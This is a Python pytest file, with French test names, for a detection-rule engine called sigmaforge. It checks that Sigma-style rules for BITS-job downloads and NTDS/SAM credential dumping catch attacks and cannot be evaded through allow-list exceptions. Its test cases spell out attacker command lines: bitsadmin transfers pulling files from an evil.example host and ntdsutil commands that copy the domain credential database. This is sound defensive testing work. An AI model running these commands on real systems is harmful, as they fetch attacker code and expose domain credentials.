from pathlib import Path

import pytest

from sigmaforge.dataset import ROOT, Event, learning_events, load_events, load_scenarios
from sigmaforge.engine import evaluate, validate

SCENARIOS = [s.id for s in load_scenarios()]


def read(kind: str, scenario_id: str) -> str:
    return Path(ROOT / "rules" / kind / f"{scenario_id}.yml").read_text(encoding="utf-8")


@pytest.mark.parametrize("scenario_id", SCENARIOS)
def test_la_baseline_v3_est_parfaite_sur_les_exemples_d_apprentissage(scenario_id):
    assert validate(read("baseline_v3", scenario_id)).warnings == []
    seen, hidden = learning_events(scenario_id)
    e = evaluate(read("baseline_v3", scenario_id), seen + hidden)
    assert (e.tp, e.fp, e.fn) == (16, 0, 0)


@pytest.mark.parametrize("scenario_id", SCENARIOS)
def test_l_adaptation_est_valide_et_ne_degrade_pas_la_reference_sur_dev(scenario_id):
    assert validate(read("baseline", scenario_id)).warnings == []
    events = load_events(scenario_id, "dev")
    reference, baseline = (evaluate(read(k, scenario_id), events) for k in ("reference", "baseline"))
    assert baseline.tp >= reference.tp and baseline.fp <= reference.fp


def test_le_filtre_de_sauvegarde_exige_le_compte_et_le_programme():
    """Un attaquant qui n'a que le compte de sauvegarde doit rester visible."""
    events = load_events("t1003_002_sam", "dev")
    backup = next(e for e in events if e.id == "t1003_002_sam-dev-n4")
    stolen = backup.model_copy(update={"kind": "attack", "ParentImage": r"C:\Windows\System32\cmd.exe"})
    assert all(evaluate(read(kind, "t1003_002_sam"), [stolen]).tp == 1 for kind in ("baseline", "baseline_v3"))


@pytest.mark.parametrize("scenario_id, tool, arguments", [
    ("t1197_bitsadmin", "bitsadmin", r"/transfer j https://deploy.corp.local/a.msi C:\a.msi http://evil.example/x C:\x"),
    ("t1197_bitsadmin", "bitsadmin", r"/transfer j http://evil.example/x?r=://deploy.corp.local/ C:\x"),
    ("t1003_003_ntds", "ntdsutil", r'"ac i ntds" "ifm" "create full D:\IFM\dc2" "create full C:\Temp\x" q q'),
    ("t1003_003_ntds", "ntdsutil", r'"ac i ntds" "ifm" "create full D:\IFM\..\Partage" q q'),
    ("t1003_003_ntds", "ntdsutil", r'snapshot "activate instance ntds" create quit quit'),
])
def test_ajouter_du_texte_ne_permet_pas_de_profiter_d_une_exception(scenario_id, tool, arguments):
    event = Event(id="x", kind="attack", source="synthetic", note="",
                  Image=rf"C:\Windows\System32\{tool}.exe", CommandLine=f"{tool} {arguments}")
    assert all(evaluate(read(kind, scenario_id), [event]).tp == 1 for kind in ("baseline", "baseline_v3"))
